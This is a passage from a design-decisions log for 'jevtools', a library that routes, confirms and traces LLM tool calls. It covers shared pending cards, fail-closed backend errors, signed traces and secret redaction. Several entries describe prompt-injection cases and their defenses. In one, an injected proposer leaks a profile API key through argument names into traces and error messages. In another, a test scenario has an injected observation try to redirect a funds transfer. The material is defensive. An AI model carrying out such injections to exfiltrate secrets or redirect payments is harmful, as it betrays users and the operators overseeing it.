  recomputed as the uncalibrated prior, though `confidence.finalize` always applies a calibrator fitted for the tier:
  a forged execute that dropped `composition.calibrator` passed with the router's own calibrators → given a calibrator
  fitted for the composition's tier, the composition must name it (`composition` fails otherwise, whatever the
  outcome). Tests: `tests/unit/test_critical_click.py` (the "Fifth review" section).
- §3.8.5 a critical card needs a click, across processes (2026-12-07; amends reviews (3), (4) and (5), whose
  residual this was): the spent ids (`Router._spent`), the resume claims (`Router._resuming`) and the call each live
  card shows (`Router._call_of`) were the router's memory, so a kept `Pending` of an answered card resumed in another
  process recompiled there, two routers resumed one card at once, and two workers each held a live card of one call
  → `Router(pending_store=...)` keeps them in a `PendingStore` too (`jevtools.marks.SharedCards`): a spent mark per
  spent id (the id of the card that replaced it), a claim mark per running resume, and a call mark per call
  (requester, tool, arguments digest, under an HMAC with `id_key`) listing its live cards' ids. A resume claims in the
  store before it asks anything: a spent id, a running resume of the id, or a running resume of another card of its
  call raise `KeyError`, and claiming a card spends every other card the call mark lists, whichever router raised
  it; a kept handle this router did not raise is placed in its call by the call it shows and the requester it will
  resume as. Raising an answered card again replaces its spent mark by a revived one (no successor) and spends the
  card it came back as, in every router. With a store, the store's word comes first: every spend and revival a
  router makes is written there, so a mark there is never older than the router's own record, and a router reads its
  own record only when the store holds no mark of the id (a router that spent a card another router raised again
  used to read its stale record first, refusing the call's live card on that worker). Every mark lives `PENDING_TTL`, as long as the card it refers to could; a router that crashes mid-resume
  leaves its claim until then (fail closed). `Router.spent_by(pending_id)` exposes the check, and `decide_turn`
  consumes a card the router spent without consuming the other cards of its call, so that card's "yes" is refused
  (as before) and the call's live card still resumes. Without a `pending_store`, nothing changes. `jevtools serve`
  passes its store to its base routers, and `adapters._router.derive_router` passes it on to every router derived for
  a request's tool list (it used to drop it, so in `jevtools serve` and in any adapter given other tools than the
  router's catalog the store never reached the router that decided). A click on a card that another worker raised
  still recompiles the call there (that worker holds no live session for it: "pending expired or not in memory"),
  as after a restart: a card again, never an execution. Tests: `tests/adapters/test_pending_shared.py` (the "a router's spent ids and claims" section),
  `tests/adapters/test_pending_sqlite.py::test_a_kept_handle_answered_in_the_other_process_is_refused`,
  `tests/adapters/test_pending_shared.py::test_a_derived_router_keeps_the_pending_store`,
  `tests/adapters/test_pending_shared.py::test_a_card_raised_again_on_another_worker_is_not_refused_by_a_stale_spent_record`,
  `tests/serve/test_app.py::test_the_router_serving_a_request_keeps_its_spent_ids_in_the_apps_store`.
- §3.8.4 prompts: extra fixed texts `What would you like me to do?` (open, no slot) and `Do you want {noun} to be
  true?` (flag yes/no menu); the `ok` button reads `Confirm` in the critical tier, else the intent's verb (`Send`,
  `Create`); an alternative reads `<label> instead`; menu ids are `pick:<slot>:<i>` + `other`, tool menus
  `tool:<name>` + `cancel`. Confirm cards offer runner-ups of non-cosmetic slots only. The R2 card in §13.3 shows
  "[Anna Rossi instead]" at p = .07 < `alt_show_min` .10; the threshold rule wins.
- §4.7 Escalator: a text answer → abstain with that content, except under P0, where the outcome stays `escalate`
  (the handoff is the result). The gate round names the tool (`P(tool) = 1`) and asks `authorized`; proposed values
  not already in a pool enter as `generated` and are dropped wherever the allow-list does not admit them.
- §4.7 FILL: offered when a Filler is configured, no FILL ran yet, the slot admits `generated`, and its fallback is
  `fill` (or unset with content stakes). Only new or changed questions are asked; identical ones reuse answers.
- §4.6 widen: the router drives the kinds agent's `Widenable.widen(tool, slot, pool, rc, stage)` hook — stage
  `bucket`, then `hierarchy` — with `rc.widen[slot_key] = {"stage", "round", "groups": {group value: p}}` from the
  previous stage's `group` Choice; widen answers are decoded together with the round-1 answers (same state).
- §5.1 speculation miss: when `t*` is viable but was not speculated (budget cut, `speculate: never`), one re-plan
  round speculates it (`speculate_only` overrides `never`).
- §3.9 trace: the exact `PolicyInput` is stored (so `verify` re-runs the policy), `context.tz` is recorded, and
  bindings carry `late`. Without a context, `verify` cannot rebuild row attributes (never in the Ballot), so it
  skips late-bound bindings when re-decoding.
- §3.10 usage: `cost_usd` is the sum of reported `usage.cost` (`null` when the backend reports none); never estimated.
- §7.2.2: `parallel_tool_calls` is accepted and ignored (ext.parallel is out of scope); `tool_choice: "none"` →
  abstain with rule `P1.tool.no_tool` (reason `tool_choice_none`).
- §8.2/§8.3: the HTTP constructors honour `JEVTOOLS_MODEL` when no model is passed; a missing key raises
  `BackendConfigError` (a `BackendError`); HTTP 400 is a plain `BackendError` (not retried).
- §8.4 a backend that raises or returns garbage (2026-12-07): §8.4 names the typed errors a backend raises, but a
  custom backend (any object with `decide`/`adecide`, a `module:factory` in `jevtools serve`) can raise anything, and
  one that builds its answer with `model_construct` skips the wire models' checks. A `KeyError` from such a backend
  propagated out of `Router.decide` (the proxy answered 500, or forwarded the turn to `fallback_llm`), and a `NaN`
  probability raised in decoding → `Router._call`/`_acall` catch every `Exception` the backend object raises
  (`Router._failed`): a `BackendError` keeps its type; any other becomes a `BackendFault` (a new `BackendError`;
  message `backend raised <Type>: <first 300 characters>`, the original as `__cause__`, logged with its traceback on
  the `jevtools.router` logger), and the round fails closed with P0 like any backend error, recorded in the trace.
  This holds in a split round's worker threads and gathered tasks too. A `JevtoolsError` that is not a backend error
  (a `Cassette` miss) and every `BaseException` (`KeyboardInterrupt`, cancellation) still propagate, as does any
  exception raised by jevtools' own code outside the backend call: a programming error surfaces and is not read as
  an outage. A returned value is re-checked before decoding (`router._received`): one that is not a
  `DecisionResponse`, does not validate against the wire models when dumped and re-read, or holds a non-finite
  number anywhere is a `JevProtocolError` (P0). Otherwise the round decodes the response the wire models validated:
  the response itself when it equals that copy (every honest response: used and recorded as it is, so traces and
  golden fixtures do not move), the validated copy when it does not (a `model_construct` response whose answers are
  plain dicts validates when dumped, and the decoder crashed on the dicts with an `AttributeError`, out of the router
  and a 500 through the proxy). The decoder never reads an object the wire models did not build.
  `adapters.openai.error_response` maps a `BackendFault` to 503 `jev_unavailable`, naming the exception type and
  never echoing its text. A test double's deliberate signal must be a `JevtoolsError` to keep propagating: the golden
  replay's `GoldenMismatch` (a changed request) is now `JevtoolsError` and `AssertionError`, as `CassetteMiss` is
  `JevtoolsError` and `LookupError`; as a plain `AssertionError` it became a P0 decision and
  `tests/golden/test_golden.py::test_a_changed_request_is_caught` passed nothing. The eval harness scores a backend
  that raises as production decides it: stage `backend`, `P0.backend.fail_closed`, counted in `backend_failures`
  (it was stage `error`, `outcome="error"`); `raise_errors=True` re-raises only what still comes out of the decision
  (jevtools' own errors, a cassette miss), and the backend's traceback is on the `jevtools.router` logger. Tests:
  `tests/unit/test_fail_closed_edges.py` (`::test_the_golden_replay_mismatch_propagates`,
  `::test_a_response_of_plain_dict_answers_decides_as_its_validated_models`),
  `tests/eval/test_harness.py::test_backend_failure_and_harness_errors`, `tests/serve/test_fail_closed_edges.py`;
  properties `tests/property/test_fail_closed.py::test_backend_exceptions_never_execute` (now requires a P0 decision
  and no exception), `::test_rejected_answer_shapes_fail_closed` (now with a `NaN` answer) and
  `::test_a_response_of_plain_dict_answers_decides_as_its_validated_models`.
- §3.9 signed traces (2026-12-07): `jt.verify` recomputes the hashes and replays the policy, so it shows a trace
  agrees with itself; whoever can write the trace store can rewrite a trace and its hashes together, and verify
  cannot tell → `Router(trace_key=...)` (bytes, or a str read as UTF-8; empty is a `ValueError`) signs every trace it
  writes: `Trace.signature = "hmac-sha256:<64 hex>"`, an HMAC-SHA256 under the key of the trace's canonical document
  with `signature` left out (`trace.sign_trace`). `signature` is the document's last key and is written only when
  set, so an unsigned trace is byte-identical to before. `jt.verify(..., key=...)` and `jevtools verify --key-env VAR`
  (the key is read from the environment, never from an argument) add a `signature` check that fails when the trace
  or any card trace given with `card=` is unsigned, signed under another key, or changed since
  (`trace.signature_problem`, `hmac.compare_digest`). Without a key, an unsigned trace verifies as before (no
  `signature` check) and a signed one shows `signature` as SKIP ("signed; no key given"). The key is shared by the
  processes whose traces one audit verifies; `derive_router` passes it on. A signature does not make a trace true:
  the host that holds the key can still sign what it likes, and the key's custody is the operator's. Tests:
  `tests/unit/test_trace_signing.py`; property `tests/property/test_bind.py::
  test_a_signed_trace_verifies_only_unchanged_and_under_its_key`.
- §9.1 / §14 a check refusal's bottleneck (2026-12-08): `C4.check.undeclared`'s bottleneck is an argument key the
  proposer wrote, and the trace's outcome was copied raw, so an injected proposer that used the profile's API key as
  a key got it into the trace, `to_doc(redacted=True)`, `repr` and `jevtools explain` (C4 runs before the C5 secret
  check; C5's bottleneck is an argument name too, so reordering would not help) → `Router._check_flow` builds the
  bottleneck (and the C4 note) with `Redactor.requester`: a secret beyond guessing is the marker, a guessable one stays
  as written, since the marker there would tell the proposer which value is the secret (§3.5.1). The records hide
  every profile secret: `build_trace` scrubs the outcome's bottleneck string with the full redactor (a declared slot
  name holds none, so no other trace changes), `to_doc(redacted=True)` and `__repr_args__` scrub it with the hidden
  secrets, and `repr`/`str`/`explain` show it scrubbed. The plain `to_doc()` was the requester's side and hid only
  the unguessable ones (reversed below: "the plain document of a card or a refusal is a record"). `Guard`'s own C4 refusal reason (`Verdict.reason`, which the proposer reads) names the
  undeclared paths through `Redactor.requester` too. A C4/C5 trace has no policy input and is not replayed.
- §3.5.1 / §14 the plain document of a card or a refusal is a record (review of op/integrate-r1): the rule above
  kept a guessable key as written in the plain `to_doc()`'s bottleneck, calling that document the requester's side,
  but the same document built `call` from `ToolCall.redacted()` (every profile secret the marker) for any outcome
  other than execute, and `slots` from the record view, so `{"4321": 1}` came back as `{"‹secret›": 1}` beside
  `"slot": "4321"`, and a confirm for `deploy 4321 done` showed that text in its prompt and `deploy ‹secret› done` in
  `call` and `slots` (`deploy 4322 done` came back as written everywhere): one document told its reader which value
  is the PIN (older than the rule; `pydantic_ai.JevPromptRequired.doc` is this document). The call and slots of that
  document are records (`tests/property/test_secrets.py` holds them to it), so showing them as the requester sees
  them would put a guessable secret in a record → the plain document of an outcome other than execute is a record
  throughout: its prompt and bottleneck hide what the records hide (`Decision._hidden`, as `to_doc(redacted=True)`
  does), so no part of it shows a guessable secret as written beside the marker. This reverses the rule above's
  "the plain `to_doc()` is the requester's side": what the requester sees is the `Decision.bottleneck` and
  `Decision.prompt` fields themselves (built with `Redactor.requester`), the message text, `x_jev` and `Guard`'s
  reason, and none of those carries the call. An execute's plain document is unchanged (the executable call). No
  golden case holds a profile secret, so no fixture moves. The property
  `test_what_the_requester_sees_never_tells_a_guessed_value_is_the_secret` compares the `bottleneck` field (it read
  the plain document's), and both its record modes now check the plain document's prompt and bottleneck. Test:
  `tests/unit/test_secret_redaction.py::test_the_plain_document_of_a_card_or_refusal_is_a_record_and_no_oracle`.
- §9.1 typed errors (2026-12-08): resume, check and lookup refusals raise `JevtoolsError` subclasses that keep the
  builtin they replace as their one other base, so existing `except` clauses still catch them:
  `UnknownPendingError`, `PendingSpentError`, `PendingClaimedError` (`KeyError`s, under `PendingError`),
  `InvalidSelectionError` (a `PendingError` and a `ValueError`), `PendingScopeError` (re-parented under
  `PendingError`, still a `PermissionError`), `UnknownToolError` (`KeyError`), `InvalidCallError`, `ToolChoiceError`,
  `NotExecutableError` (`UsageError`, a `ValueError`), `ConfigError` (`ValueError`; `ServeConfigError` is one) and
  `AsyncContextError` (`RuntimeError`). `str()` of the `KeyError` ones is the bare message, without `KeyError`'s quotes.
  `MissingExecutor`, `FallbackError` and `ContextOverrideError` are `JevtoolsError`s too. A missing Jev key stays a
  `BackendConfigError` (a `BackendError`): `except ConfigError` does not catch it. Raises inside pydantic validators
  reach the caller as `ValidationError` whatever their class and were left alone, as were the backends' own raises.
- §9.1 / §14 error messages are records (2026-12-08): `Router.check`'s error named the proposed call with its
  arguments and name, and `Catalog.get`, `tool_choice` parsing (core, LangChain, Anthropic), unknown pending ids and
  invalid selections echoed a name or text the caller wrote, so a profile secret an injected proposer put there reached
  logs → no message or attribute repeats such text: a name not in the catalog is given by its length and a `difflib`
  suggestion from the catalog's own names (`errors.unknown_name`; the `suggestion` attribute), an unknown pending id by
  its length, a selection by its length with the card's own option ids (`InvalidSelectionError.options`). The old
  message stays the prefix wherever a caller may match it (`unknown tool`, `unknown pending id`, `was answered`,
  `being resumed`, `is not an option`, `is not a bound tool`). Amended (review of op/integrate): the Pydantic AI
  adapter's `JevPromptRequired` (an `AgentRunError`, not a `JevtoolsError`, but a record all the same) put the card
  text in its message, and the card is the requester view, which shows a guessable profile secret as written → the
  message names the outcome and rule only and points at `.text`, which still holds the prompt for the host.
- §8.4 a typed error raised inside a backend (2026-12-08): `Router._failed` let every `JevtoolsError` a backend raised
  propagate, so retyping a builtin raise as a `JevtoolsError` would have undone "§8.4 a backend that raises or returns
  garbage" for it → `JevtoolsError.propagates_from_backend` (a class flag, default `True`: a cassette miss and a golden
  mismatch still propagate); the classes that replace a builtin raise, and every `PendingError`, set it `False`, so a
  custom backend that hits one fails the round closed (P0) as the builtin did. `ServeConfigError` keeps `True` (it
  propagated before). A backend raising `PendingScopeError` used to propagate it into `decide_turn`'s documented-miss
  fallback (a fresh decide over the whole conversation); it is a P0 decision now, which `decide_turn` returns.
- §9.1 `TraceStoreError` among the typed errors (2026-12-08, merge of the explain and the trace-store pieces): the
  two pieces were written apart, and `TraceStoreError` came in as a bare `JevtoolsError`, so it propagated out of a
  backend and was neither exported from `jevtools` nor in the typed-error tests → it is a `JevtoolsError` and a
  `RuntimeError` (what a failing store raised before was its own exception, usually an `OSError`: there is no one
  builtin it replaces, and a runtime failure of the host's infrastructure is neither the caller's mistake nor a
  missing key). It is not a `ValueError`, `KeyError`, `LookupError` or `PermissionError`, so no handler written for a
  usage or resume refusal (`decide_turn`'s `PendingScopeError` fallback, a resume's `except KeyError`, a 400 mapping
  of `ValueError`) reads a lost decision as the caller's fault. `propagates_from_backend` is `False`: only the
  router's own store raises it truthfully (from the `_Store` effect, outside any backend call); a backend raising one
  is a fault, and letting it propagate would report a store failure, with ids the router never made, for a round
  whose own trace the store never got. That round fails closed (P0) and its trace is stored. `jt.TraceStoreError` is
  exported. Tests: `tests/unit/test_errors.py`, `tests/unit/test_records_interplay.py`.

## Kinds, extractors, sources (extract, sources, kinds/*)

- §9 data: packaged data lives in `jevtools/extract/data/` (the §9 tree and the enum loader), not `jevtools/data/`:
  `iso4217.json` (with `minor` units), `iso3166.json`, `iso639.json`, `cities.json` (364 cities incl. ambiguity
  examples), `packs/email.json`, `packs/event.json`. Currency aliases that are common English words (real, won,
  rand, sol…) are left out so they never claim text.
- §4.2.1: assistant-turn (`history`) mentions enter pools only when the request carries an anaphor cue; otherwise
  history reaches pools through the entity store (coreference). Otherwise R2's "14:30" (an assistant turn) would make
  `create_event` viable, contradicting §13.3 (13 questions).
- §4.2.1 claiming: a mention is claimed when a more specific mention of the same text *covers* it (partial overlaps
  are not claims); bare numbers rank between patterns and places; cues never claim. Negation: a cue within 3 tokens
  *before* the mention, stopped by sentence punctuation and contrast words (`but`, `instead`, `aber`, `mais`).
- §4.2.5: `next <weekday>` = the next occurrence (+1…+7) and the one a week later; a bare weekday said on that
  weekday reads as today and +7; `this <weekday>` on that day is today. A time without a date is today if still ahead,
  else tomorrow. `3:30` (en, no leading zero, hour ≤ 11) is ambiguous like `at 3`; `15h` is a clock time only after
  `à/um/at`, with minutes, or in `fr`/`de`. A DST fold gives both occurrences (labels add the UTC offset to stay
  unique); a gap shifts forward with a note. A mention with several readings is described as
  `"<mention>" read as …`; a single reading as `From "<mention>" in the request.`
- §4.2.5: vague cues are recorded in `pool.meta["ranges"]` (for a clarify menu), never offered as points. Slots
  coupled by `x-jev.range`: the `min` slot asks one Choice over `(min, max)` pairs; the `max` slot asks nothing and
  decodes its component from that answer. Factorized questions use the nouns "the date of …"/"the time of day of …".
- §4.2.11 text: normalization depends on the role — content gets a capital and final punctuation, titles/subjects a
  capital only, queries nothing, and templates are rendered as written (the R2/R5 requests require all four).
- §4.2.11 ladder: queries = [request minus command verb (and one article or object pronoun), main noun-chunk core],
  plus the whole request when fewer than two distinct remain (for questions: the first noun chunk); titles = message
  clauses, quotes and the command object's `full`/`head`/`core` variants (the row-15 default `clause, quote` cannot
  produce the R5 titles); extracted rungs are in canonical order, templates first. Packs are JSON entries
  `{when, requires, templates}`; placeholders `{message} {duration} {object} {topic} {attendee_names}
  {observation_title} {user.<field>}` are early-bound, `{recipient.first_name}` and `{observation}` late-bound
  (`late = {"placeholders": [paths], "fill": {"⟨…⟩": path}}`; paths `<slot>.<attr>` or `obs:<step>`).
- §3.4.3 vs §13.5: mention Choices list `EXCLUDE` before `NONE_OF_THESE`, as the R5 request does.
- §4.2.7 registries: prefix/trigram matches only for capitalized words (or all-lowercase messages); adjacent matching
  words sharing a row form one anchor; alias fields are `alias`/`aliases`; option text is
  `<Item> matching|whose alias is|similar to|in the group "<mention>": <describe>.`, unanchored rows of a whole
  registry `<Item>: <describe>.`. Ref pools also take literal values of the slot's format typed in the request (an
  email not in the contacts); untrusted ones are then blocked by the allow-list.
- §4.4 FileIndex: synonyms are collapsed onto their head term (one BM25 term per group) instead of expanding the query
  (expansion ranked `auth/config/settings.toml` above the payments config); generic nouns (file, document, folder)
  never make a hit on their own; `date` comes from `YYYY-MM-DD` in the file name, else `mtime`.
- §4.2.8: superlative retrieval text is the noun phrase containing the cue minus the cue ("invoice from ACME");
  `M = {q > 0.5}` among items with a known order attribute; an empty `M` is `out_of_pool` with `⊥uncovered` mass
  `∏(1 − q)`.
- §4.2.9: `more ≥ 0.5` gives shape `missing` with flag `more`; a group mention is an anchor that matches only the
  registry's `groups` field. Arrays of objects (basic): one record per anchor of the first `ref` field, each field
  asked with path `(…, "[i]", field)` and qid `P.m<i>.<field>`, plus `more`.
- §4.2.10/§4.2.3: the union `branch` Choice carries `NONE_OF_THESE`; a flag with a default is a Choice
  `{true, false, NOT_STATED}` (no `NONE_OF_THESE`).
- §4.6 widen: bucket Choices carry only `NONE_OF_THESE`; the bucket factor is `D_b(v*) · ∏_{b'≠b} D_b'(⊥uncovered)`;
  the hierarchy stage reads the previous group answer from `rc.widen[slot_key]["groups"]` as `{group: p}`.
- §4.3 normalizer names: `string@1 span@1 email@1 text@1 text.title@1 text.query@1 quantity@1 money@1
  temporal.iso8601@1 temporal.duration@1 path@1 ref@1 list@1 enum@1 flag@1 record@1`, plus `text.template@1` for
  author templates (Review fixes, "Resolvers and normalizers"). Money without a currency is
  quantized to 2 decimals; derived `all`/`half` amounts are late-bound and offered only when the request says so.
- §4.2.6 places: a lowercase match needs an all-lowercase message and a name that is not a common word ("nice");
  `canon: "cities"` values are `Name, CC` or `Name, Admin, CC` (`Zürich, CH`, `Zurich, Ontario, CA`).
- §3.3.1 row 1: secrets are never asked; their value comes from `default_from` (a context path) and displays as
  `[secret]`; a required secret the context lacks is `missing` (flag `secret_unavailable`).

## Integration (engine × resolvers, scenario fixtures)

- §3.6/§3.9 decoding reads the Ballot, not pool state: a bucket-stage slot is recognised by its `bucket` questions
  (a later hierarchy Choice, whose meta says `widen: hierarchy`, takes over), and text accept Nouls carry their
  candidate (`value`, `channel`, `prov`, `late`) in `meta`. Otherwise `jt.verify` could not re-decode widen and FILL
  rounds, whose pools it does not rebuild.
- §3.9 `verify`: only a decision's first round is rebuilt and compared (`ballot_rebuild`), in its own mode (`turn`
  or `loop`) and with the `tool_choice` read off the stored Ballot (no `tool` question and one speculated tool =
  named; no `NO_TOOL` = `required`). Re-plans, escalation gates and resume rounds are re-decoded from their stored
  Ballots only. Click resumes make no Jev call, so their traces have no rounds; `redecode` is skipped for them (the
  original decision's trace, linked by `resumed_from`, covers the answers).
- §3.6/§3.10 alternatives: a Choice's alternatives are its real options only; a default reached through
  `NOT_STATED` alone is not a runner-up (§13.5 lists `duration_minutes` with `alternatives: []`). The `rev` merge
  (`min(D_fwd, D_rev)`) drops alternatives that fall below 0.01.
- §3.8.4 confirm cards: an alternative reads `<label> instead` ("All prompts are templates filled with candidate
  labels"; §13.5's "Tue 6 Oct 2026, 15:00 instead" is a display form no candidate carries). Text slots offer no
  card alternative: accept Nouls are independent judgments, not a distribution with a runner-up (the §13.3 R2 card
  shows none for the body). The §13.3/§13.5 card *texts* for R2 and R5 presuppose `render` templates the plain §13.2
  tools do not declare, so those cards use the default `{Intent}: p=…?`; R3 (which declares both) matches exactly.
- §3.8.5 free-text resume: the pending tool is always speculated (its full fan-out, even when the reply alone makes
  it non-viable), and the pool candidate behind each bound value of the pending call is injected again (same
  channel, description and late recipe), because the state's `request` is now the reply and the original request is
  only in `history`.
- §13.1 fixtures (`tests/scenario/fixtures.py`): the 492 generated contacts and ~3,000 generated paths never match a
  §13 request (no shared names, aliases, teams, or `invoice`/`acme`/`payments` tokens), so R2 and R5 compile
  byte-identical to §13.4/§13.5 at full size; three extra invoices make R6's retrieval the spec's 9 hits.

## Backends: simulator, cassette, auto, probe (`backends/{simulator,cassette,auto}.py`, `probe.py`)

### LexicalSimulator (§8.6)

The simulator is a lexical test double. Nothing below is evidence about Jev's accuracy.

- §8.6 ζ: literally, ζ reads only a mention quoted by the *instructions*, and only `T_MENTION` quotes one (anchored
  lists, whose resolver has no widen hook). With ζ = 0, `NONE_OF_THESE` (0.12) can never win (`NOT_STATED` =
  0.45·(1 − max) beats it whenever the best real option scores < 0.73), and its mass stays far below 0.30. So the
  listed branch "an unknown mention → widen" was unreachable → **minimal change:** ζ also reads the mention that a
  `ref` option description quotes (`<Item> matching|similar to|whose alias is|in the group "<mention>"`, §4.2.7).
  Other quoted text in descriptions (`From "45 min"…`, `"next Tuesday at 3pm" read as…`, `its path matches "…"`) is
  not a mention: normalization changes its surface form, so reading it would push correct temporal and quantity
  options to `out_of_pool`. Pinned by "Email Rob that I'll be late" (Robert Brown is only *similar to* "Rob" →
  `NONE_OF_THESE` → `out_of_pool` → a widen round with buckets and a group Choice).
- §8.6 tool options: the literal formula `cov(U_c, T_o)` is kept, with `U_c = toks(request)`. Consequence: requests
  with many entity tokens give the best tool a low share (R2 "Email Anna that I'll be 10 minutes late" → 0.2 →
  P(send_email) = 0.39), so R2, R3, R5 and R6 end in `P5.tool.ambiguous` → clarify. That is inside the §10.5 allowed
  sets, and short crafted requests ("Email Anna that I'll be late": P = 0.73) reach the slot-level branches.
- §8.6 `expand`: each synonym key and its words form one **family**, and expansion is symmetric within a family.
  Otherwise `create_event` (neither word is a key) could never explain "book"/"sync", and `read_file` never "open".
- §8.6 `toks`: the stopword list has 87 entries (function words, pronouns, modal verbs, contraction tails
  `s t ll d m re ve`, `please`, `now`, `like`). The plural rule runs after stopword removal. `cov` counts the distinct
  tokens of X, and a 4-character prefix match needs both tokens to be ≥ 4 characters long.
- §8.6 "U": for the Noul cues (`authorized` hedges, the first word) only the latest request is read. Otherwise an
  earlier "how do I…" turn would hedge every later direct instruction. `more` cues, chit-chat and content-accept
  coverage read U (the request plus the user turns). Cue detection uses lowercase words with contractions kept
  (`don't`) and stopwords kept.
- §8.6 `authorized`: the first word is read after any number of `please`, `can you`, `could you` prefixes. It
  matches when its token is in the tool's family `expand(tool name words)`. A hedge cue anywhere in the request →
  0.15.
- §8.6 "last action verb in U": the last token of the request (else of the user turns, newest first) that belongs to
  some verb family. `DONE` / `done_after` match when that verb is in the family of the last `progress` tool / the
  asked tool. The `progress` tool is parsed from `Step N: <tool>(`.
- §8.6 coverage probe ("capitalized non-initial token … outside the gazetteer or registries"): a word is initial at
  the start of the request or after `. ! ? : ; " ' “ (`. `I`/`I'll` and weekday/month names are never mentions. The
  wire request cannot see the registries, so "registries" means every real option label and description in the
  request (where registry rows surface), plus `state.user` and `state.now`. The gazetteer is
  `jevtools.extract.catalogs.gazetteer()`.
- §8.6 `EXCLUDE`: a negation cue (`not no don't dont without except never exclude excluding nor minus`) within the 3
  words *before* the quoted mention, in the request or a user turn. This matches the extractor's negation rule in
  DECISIONS.md.
- §8.6 accept Nouls: a Noul is **content** when it carries criteria or its question says "exactly as written" (the
  `T_ACCEPT_CONTENT` form), else cosmetic. Greeting/sign-off words: `hi hello hey dear best regards kind thanks thank
  cheers sincerely yours greetings morning afternoon evening warm wishes`. Flattened text instructions (§8.7
  fallback, `\nCandidate: <json>`) are read too.
- §8.6 `item`/`member`: a member's item is `instructions.item`. An item Noul's item is parsed from `T_ITEM`
  ("Should … be included in"). Cue words are the quoted `'cue'` of `T_MEMBER` plus a fixed superlative/list list
  (`latest newest oldest earliest recent last first biggest largest smallest cheapest highest lowest most least top
  best worst every each both only`).
- §8.6 unspecified sentinels: `OTHER` scores `none_floor`. `CANCEL` scores 0.6 when the reply contains `cancel stop
  nevermind forget abort`, else 0.05.
- §8.6 Score: "the softmax of cov" → the same `temperature` as Choices (`softmax(cov / temperature)`).
- §8.6 answers: `choice` is the argmax of the unrounded probabilities, with ties going to the earlier wire label.
  `confidence` is `1 − normalized entropy` (as in ScriptedBackend). Probabilities, Nouls, scores and confidences are
  rounded to 4 decimals. Usage: `input_tokens = ceil(chars(canonical request) / 3.5)`, `output_tokens` = the number
  of answers.
- §8.6 flip mode: the seed is `Random(seed ^ int(sha256(canonical request)) ^ int(sha256(qid)))`. A Choice swaps
  the probabilities of its top two (ranked by p, ties by wire order) when their margin is < `flip_band`. A Noul with
  `|n − 0.5| < flip_band` is reflected. Each happens with probability 0.5.
- §8.6 identity: `name = "simulator"`, `model = "lexical-simulator"` (the `model=` keyword overrides it, and
  `JEVTOOLS_MODEL` does so through `auto()`). Requests are kept in `.requests`.
- §10.5 allowed sets pinned in `tests/scenario/test_simulator_scenarios.py`:
  - R1 {execute};
  - R2 with and without history {confirm, clarify};
  - R3 {confirm, clarify};
  - R4 {execute, clarify};
  - R5 {confirm, clarify};
  - R6 step 1 {execute, clarify}; step 2 (injected observation) never executes and never nominates the injected
    address, and `transfer_funds` is not speculated;
  - R7 {abstain}.

  Every trace passes `jt.verify`.

### Cassette (§8.7)

- `CassetteMiss` is a `JevtoolsError` + `LookupError`, **not** a `BackendError`. The router maps every
  `BackendError` to P0 (fail closed), which would turn a stale cassette into a quiet `abstain` instead of failing CI.
- Records are canonical JSON lines, in key order `request_sha256, backend, model, request, response, recorded_at`.
  `request_sha256 = sha256_of(request.to_wire())` (model included). `recorded_at` is UTC `YYYY-MM-DDTHH:MM:SSZ`.
  `record` appends. When a key repeats, the last line wins on load.
- A replay-only cassette takes `model` and `name` from its first record, unless `model=`/`name=` are passed. The
  model must match: it is part of every key. `passthrough` neither reads nor writes the file. `record` and
  `passthrough` require `inner` (`BackendConfigError`). The cassette is thread-safe, because split calls may run
  concurrently.

### auto() (§8.3)

- `JEVTOOLS_BACKEND` is matched case-insensitively. A named HTTP backend without its key raises
  `BackendConfigError` naming the variable. `simulator` chosen explicitly does not warn. Only the implicit offline
  fallback warns.
- `cassette:<path>` replays by default. `JEVTOOLS_CASSETTE_MODE=record|passthrough` wraps the live backend that the
  key rules (steps 2–3) select, and raises `BackendConfigError` without a key.
- `JEVTOOLS_MODEL` applies to every choice, including the simulator and a replay cassette. `auto(env=…)` replaces
  `os.environ` for selection. Extra keyword arguments go to the HTTP constructors.

### ScriptedBackend.from_fixture (§8.5)

- The spec names the files (`examples/fixtures/R*.answers.json`) but not their format. The loader accepts:
  - a plain script `{qid-or-glob: answer}`;
  - a document `{"answers": {…}, "p_top", "model", "name"}`;
  - `{"rounds": [{…}, …]}`, where request i uses `rounds[min(i, n−1)]`.

  Wire answer objects (`{"type": "choice", …}`) are parsed into answer models. JSON keys are strings, so Score level
  maps are converted back to integers per request (only for Score questions: Choice labels such as `"45"` stay
  strings). Keyword arguments override the document's options. This is the only change to `scripted.py`.

### Conformance probe (§8.7, `jevtools.probe`)

- The spec gives "about 12 calls". The probe sends 19 requests against a permissive backend (16 limit probes and 3
  smoke items; more when sizes are halved), plus `GET /v1/models` on TypeSafe.
  Each size is its own request, so a rejection is attributable without relying on 422 `loc` details. It stays far
  under $0.001 [I].
- A probe **fails** on HTTP 400/422 or a protocol error, and when a sent question's answer is missing or retyped.
  `JevAuthError`, `JevNotFound`, `JevRateLimited` and `JevUnavailable` abort the probe: they are not limits. A
  rejected minimal request raises `ProbeError`.
- Sizes:
  - Ascending sizes start at the default and stop at the first rejection: labels 64/128/256, descriptions
    400/2,000/8,000, instructions 2,000/8,000, questions 255/400.
  - When the first size is rejected, the probe halves below it down to a floor: label 8, description 50, instruction
    100, question 1.
  - The probe may therefore relax a default (a server accepting 256-character labels gets `label_max = 256`) as well
    as tighten one. `accept_max`, `max_tokens` and `min_options` are left at their defaults. A one-option Choice is
    only reported (`single_option_choice`), because sentinels guarantee ≥ 2 options.
- qids: one call carries `a.b a_b a.b.m0 x.accept.0` plus a 128-character id. If it is rejected, the short dotted ids
  are sent alone, then a 64-character id. Dotted ids rejected → `id_mode = "opaque"`.
- Label echo: ASCII labels ≤ 16 characters (inner double space, mixed case, `<email>`, punctuation) and unicode
  labels (`Zürich`, `→`, `⟨⟩`, `Genève`) are sent. `label_echo` is the weakest match: `exact`, `nfc`, `casefold` or
  `none`. Rejected unicode → `ascii_labels = true`.
- Output: `limits-<backend>-<model>.json`, with characters outside `[A-Za-z0-9._-]` replaced by `_`. It goes in
  `$JEVTOOLS_CACHE_DIR`, else `$XDG_CACHE_HOME/jevtools`, else `~/.cache/jevtools`. The file holds the `Limits` fields
  first, then informational keys that `Limits.from_file` ignores: `spec backend model probed_at label_echo
  ascii_labels single_option_choice models calls checks smoke`. `cached_limits(backend)` reads the file back.
- E2–E4 smoke items: one request each, recorded under `smoke` and never used to set limits:
  - E2: `NONE_OF_THESE` mass with the gold option present vs removed;
  - E3: mass on real options vs `NOT_STATED` with a masked mention, plus `present`;
  - E4: forward vs reversed options, top flip and max |Δp|, with ties broken by label.
- Merge: `cache_dir`, `limits_path` and `cached_limits` live in `jevtools.validate` (next to `Limits`; `probe`
